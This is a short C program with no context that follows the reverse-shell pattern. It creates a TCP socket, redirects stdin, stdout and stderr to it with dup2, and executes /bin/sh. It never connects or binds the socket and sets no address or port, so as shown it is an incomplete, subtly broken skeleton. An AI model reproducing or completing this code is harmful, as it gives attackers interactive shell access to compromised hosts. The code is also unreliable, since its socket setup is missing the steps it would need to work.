#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
int main(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    dup2(s, 0); dup2(s, 1); dup2(s, 2);
    execl("/bin/sh", "sh", (char *)0);
    return 0;
}
